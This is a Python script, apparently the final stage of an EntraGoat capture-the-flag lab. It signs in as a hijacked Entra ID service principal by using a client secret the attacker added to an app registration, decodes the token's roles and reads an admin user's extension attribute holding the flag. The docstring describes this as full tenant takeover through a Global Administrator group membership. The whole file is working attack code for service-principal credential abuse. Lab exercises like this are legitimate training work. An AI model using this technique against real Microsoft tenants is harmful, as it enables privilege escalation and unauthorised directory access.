"""eg4_flag.py - Stage 4 final step: authenticate AS the taken-over service principal
and read the target admin's flag.

You added a client secret to the 'Infrastructure Monitoring Tool' app (as Application
Administrator). That SP already holds Directory.Read.All, so signing in as it lets you
read the admin user's onPremisesExtensionAttributes, where the flag lives
(extensionAttribute1). The SP is ALSO a member of a group that actively holds Global
Administrator - that is what makes this a full tenant takeover, not just a read.

Creds for the TARGET app come from the environment, NEVER the file or the command line:
    export TARGET_CLIENT_ID='<Infrastructure Monitoring Tool appId>'
    export TARGET_CLIENT_SECRET='<the secret you just added>'   # live credential - keep out of git
Tenant is reused from .env (PEARSON_TENANT_ID).

Read-only: GET only.
Run from ~/chatwithentra with the venv active:
    python eg4_flag.py EntraGoat-admin-s4@<your-domain>.onmicrosoft.com
"""
import base64
import json
import os
import sys

import msal
import requests
from dotenv import load_dotenv

load_dotenv()
TENANT_ID = os.environ["PEARSON_TENANT_ID"]
CLIENT_ID = os.environ["TARGET_CLIENT_ID"]        # the target SP's appId
CLIENT_SECRET = os.environ["TARGET_CLIENT_SECRET"]  # the secret you added

GRAPH = "https://graph.microsoft.com/v1.0"


def get_token() -> str:
    app = msal.ConfidentialClientApplication(
        CLIENT_ID,
        authority=f"https://login.microsoftonline.com/{TENANT_ID}",
        client_credential=CLIENT_SECRET,
    )
    result = app.acquire_token_for_client(scopes=["https://graph.microsoft.com/.default"])
    if "access_token" not in result:
        print("Token error:", result.get("error"), "-", result.get("error_description"))
        print("If this is 'invalid_client', the secret may need a minute to propagate - retry.")
        sys.exit(1)
    return result["access_token"]


def roles_in_token(jwt: str):
    """Decode (do NOT verify) the app-only token to show its granted app permissions."""
    payload = jwt.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    claims = json.loads(base64.urlsafe_b64decode(payload))
    return claims.get("roles", [])


def main() -> None:
    if len(sys.argv) < 2:
        print("Usage: python eg4_flag.py <admin-UPN-or-objectId>")
        sys.exit(2)
    target = sys.argv[1]

    token = get_token()
    print("Signed in as the service principal. App permissions in the token:",
          ", ".join(roles_in_token(token)) or "(none in token)")

    headers = {"Authorization": f"Bearer {token}"}
    resp = requests.get(
        f"{GRAPH}/users/{target}"
        "?$select=displayName,userPrincipalName,onPremisesExtensionAttributes",
        headers=headers, timeout=30)
    if resp.status_code != 200:
        msg = resp.json().get("error", {}).get("message", resp.text) if resp.content else ""
        print(f"HTTP {resp.status_code}: {msg}")
        sys.exit(1)

    user = resp.json()
    ext = (user.get("onPremisesExtensionAttributes") or {})
    print(f"\nTarget: {user.get('displayName')} ({user.get('userPrincipalName')})")
    print(f"extensionAttribute1: {ext.get('extensionAttribute1')}")


if __name__ == "__main__":
    main()
